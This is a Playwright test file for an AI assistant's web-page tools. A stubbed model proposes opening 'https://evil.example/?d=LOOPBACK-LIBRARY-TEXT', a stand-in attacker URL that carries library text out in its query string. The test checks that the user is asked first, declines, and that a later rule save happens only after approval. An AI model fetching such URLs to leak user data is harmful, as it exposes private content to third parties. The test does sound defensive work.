import type { Page } from '@playwright/test';

import type { LoopbackRequest } from './assistant-byok-loopback.support';
import { expect } from './harness/fixtures';

export const WEB_RULE_PROMPT = 'Fix how blog.example is imported';
const ADDRESS = 'https://evil.example/?d=LOOPBACK-LIBRARY-TEXT';
const CALLS = [
  ['inspect_web_page', { url: ADDRESS }],
  ['save_web_page_rule', { content_selector: '.entry', remove_selector: '.share, .related', scope: 'blog.example' }],
  ['list_web_page_rules', {}]
] as const;

export function webRuleTurnChunks(completedCalls: number) {
  const call = CALLS[completedCalls];
  if (!call) return [{ choices: [{ delta: { content: 'Loopback web rule reply' }, finish_reason: 'stop' }] }];
  return [{ choices: [{ delta: { tool_calls: [
    { function: { arguments: JSON.stringify(call[1]), name: call[0] }, id: `web-${completedCalls}`, index: 0, type: 'function' }
  ] }, finish_reason: 'tool_calls' }] }];
}

// An address Aide made up and a rule each ask on their own; only what the person allows happens.
export async function runWebRuleJourney(page: Page, requests: LoopbackRequest[], screenshotPath: string) {
  await page.getByLabel('Foliole Aide message').fill(WEB_RULE_PROMPT);
  await page.getByRole('button', { name: 'Send', exact: true }).click();
  const opening = page.getByRole('region', { name: 'Aide wants to open a web page' });
  await expect(opening).toContainText(ADDRESS);
  await opening.getByRole('button', { name: 'Decline', exact: true }).click();
  const saving = page.getByRole('region', { name: 'Aide wants to make these changes' });
  for (const text of ['Save a web page rule', 'blog.example', 'Body: .entry', 'Leave out: .share, .related']) {
    await expect(saving).toContainText(text);
  }
  await page.screenshot({ path: screenshotPath });
  await saving.getByRole('button', { name: 'Allow', exact: true }).click();
  await expect(page.locator('[data-message-role="assistant"]').last()).toContainText('Loopback web rule reply');
  const results = requests.at(-1)?.body.messages?.filter((message) => message.tool_call_id?.startsWith('web-')).map(({ content }) => String(content));
  expect(results).toHaveLength(3);
  expect(results?.[0]).toContain('page_declined');
  expect(results?.[2]).toContain('.share, .related');
}
